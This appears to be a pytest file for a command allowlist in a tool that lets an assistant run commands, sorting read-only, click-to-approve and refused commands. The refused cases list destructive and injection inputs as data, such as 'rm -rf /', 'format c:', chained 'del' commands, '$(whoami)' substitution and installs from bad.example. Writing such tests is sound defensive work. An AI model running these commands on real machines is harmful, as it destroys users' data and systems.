"""Which commands may run. There is no shell, so nothing can be chained or hidden."""

import sys
from pathlib import Path

import pytest

from benchmate import shell
from benchmate.tools import ToolError


def parse(command):
    return shell.parse(command, Path)


@pytest.mark.parametrize("command", [
    "ipconfig /all", "ping -n 4 192.168.1.1", "git status", "git log --oneline", "git branch -a",
    "pip list", "tasklist", "netstat -ano", "arduino-cli board list", "port 8080", "node -v",
    "python -m pip list", "winget search kicad", "ipconfig.exe", "systeminfo"])
def test_looking_needs_no_click(command):
    assert parse(command)[1]


@pytest.mark.parametrize("command", [
    "pip install pyserial", "winget install KiCad.KiCad", "git push", "git commit -m \"first\"",
    "arduino-cli compile --fqbn arduino:avr:uno blink", "python plot.py",
    "arduino-cli upload -p COM3 --fqbn arduino:avr:uno blink", "npm install three"])
def test_changing_waits_for_a_click(command):
    assert not parse(command)[1]


@pytest.mark.parametrize("command", [
    "", "powershell -c dir", "cmd /c del x", "del C:\\x", "rm -rf /", "format c:", "curl a.com",
    "ping a & del b", "git status; rm x", "git status && del x", "pip list | clip", "git log > x",
    "ping $(whoami)", "ping %PATH%", "git -c core.pager=calc log", "git log --output=x",
    "git diff --ext-diff", "python -c \"import os\"", "python -m http.server", "pip install -r x",
    "pip install --index-url http://bad.example x", "npm install --global x y",
    "git branch -D main",
    "git remote add x http://bad.example", "git tag v1", "winget install x --override y",
    "ping `calc`", "git status\ndel x", "shutdown /s", "reg add HKCU", "git push --force",
    "git clone http://bad.example", "node evil.js", "ping \"a\" \"&calc\"", "\"git status",
    "code --install-extension x", "arduino-cli config set x y", "port 99 1"])
def test_everything_else_is_refused(command):
    with pytest.raises(shell.NotAllowed):
        parse(command)


def test_a_file_must_be_in_an_approved_folder():
    def check(path):
        raise ToolError(f"{path} is outside")
    for command in ("python C:/Windows/x.py", "arduino-cli compile C:/x"):
        with pytest.raises(ToolError, match="outside"):
            shell.parse(command, check)


def test_a_planted_program_is_not_used(tmp_path, monkeypatch):
    planted = tmp_path / ("git.exe" if sys.platform == "win32" else "git")
    planted.write_text("#!/bin/sh\necho planted\n")
    planted.chmod(0o755)
    monkeypatch.setenv("PATH", str(tmp_path))
    with pytest.raises(shell.NotAllowed, match="not installed"):
        shell.find("git", tmp_path)


def test_it_really_runs(tmp_path):
    parts, looks = parse("python --version")
    assert looks
    if sys.platform != "win32":
        parts[0] = "python3"
    assert "Python 3" in shell.run(parts, tmp_path)
    assert "Nothing uses port 1." in shell.run(["port", "1"], tmp_path)
